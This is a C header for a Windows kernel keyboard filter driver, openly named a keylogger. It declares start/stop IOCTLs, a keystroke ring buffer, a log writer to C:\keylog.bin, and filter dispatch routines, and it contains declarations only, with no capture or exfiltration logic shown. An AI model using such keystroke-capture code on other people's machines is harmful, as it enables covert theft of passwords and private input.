// common.h — shared declarations across the keylogger driver TU's.

#pragma once

#include <ntifs.h>
#include <ntddk.h>
#include <wdmsec.h>          // IoCreateDeviceSecure, SDDL_DEVOBJ_*
#include <ntstrsafe.h>
#include <ntddkbd.h>         // KEYBOARD_INPUT_DATA, PKEYBOARD_INPUT_DATA

// The WDK defines PKEYBOARD_INPUT_DATA but never the const-pointer variant.
typedef const KEYBOARD_INPUT_DATA *PCKEYBOARD_INPUT_DATA;

#define KLOG_POOL_TAG       'goLK'   // 'KLog' little-endian — visible in !poolused
#define KLOG_DEVICE_NAME    L"\\Device\\KeyLoggerFlt"
#define KLOG_SYMLINK_NAME   L"\\DosDevices\\KeyLoggerFlt"
#define KLOG_LOG_PATH       L"\\??\\C:\\keylog.bin"

// IOCTL codes — must mirror loader/main.c.
#define IOCTL_KEYLOGGER_START \
    CTL_CODE(FILE_DEVICE_UNKNOWN, 0x800, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_KEYLOGGER_STOP  \
    CTL_CODE(FILE_DEVICE_UNKNOWN, 0x801, METHOD_BUFFERED, FILE_ANY_ACCESS)

// Per-filter-device extension. One instance per attached keyboard.
typedef struct _KLOG_FILTER_EXTENSION {
    PDEVICE_OBJECT  LowerDevice;        // returned by IoAttachDeviceToDeviceStack
    IO_REMOVE_LOCK  RemoveLock;         // PnP rundown protection
} KLOG_FILTER_EXTENSION, *PKLOG_FILTER_EXTENSION;

// Globals — defined in driver.c, accessed everywhere.
extern PDEVICE_OBJECT   g_ControlDevice;
extern volatile LONG    g_Recording;     // 0 = idle, 1 = recording
extern KEVENT           g_WorkerEvent;   // signal: data available OR state change
extern KEVENT           g_StopEvent;     // signal: driver unloading, worker exit
extern PVOID            g_WorkerThreadObject;

// Ring buffer (ring_buffer.c)
typedef struct _KLOG_RING KLOG_RING, *PKLOG_RING;
extern PKLOG_RING       g_Ring;

NTSTATUS    KlogRingCreate(_Out_ PKLOG_RING *Ring);
VOID        KlogRingDestroy(_In_ PKLOG_RING Ring);
BOOLEAN     KlogRingPush(_In_ PKLOG_RING Ring, _In_ PCKEYBOARD_INPUT_DATA Entry);
ULONG       KlogRingDrain(_In_ PKLOG_RING Ring,
                          _Out_writes_(MaxEntries) PKEYBOARD_INPUT_DATA Out,
                          _In_ ULONG MaxEntries);
ULONG64     KlogRingDropped(_In_ PKLOG_RING Ring);

// Worker thread (log_writer.c) — started by driver.c, joined in DriverUnload.
KSTART_ROUTINE KlogWorkerThread;

// Filter dispatchers (filter.c)
DRIVER_ADD_DEVICE       KlogAddDevice;
DRIVER_DISPATCH         KlogDispatchRead;
DRIVER_DISPATCH         KlogDispatchPnp;
DRIVER_DISPATCH         KlogDispatchPower;
DRIVER_DISPATCH         KlogDispatchPassThrough;

// Control device (control_device.c)
DRIVER_DISPATCH         KlogDispatchCreateClose;
DRIVER_DISPATCH         KlogDispatchIoctl;
NTSTATUS                KlogControlDeviceCreate(_In_ PDRIVER_OBJECT DriverObject);
VOID                    KlogControlDeviceDestroy(VOID);
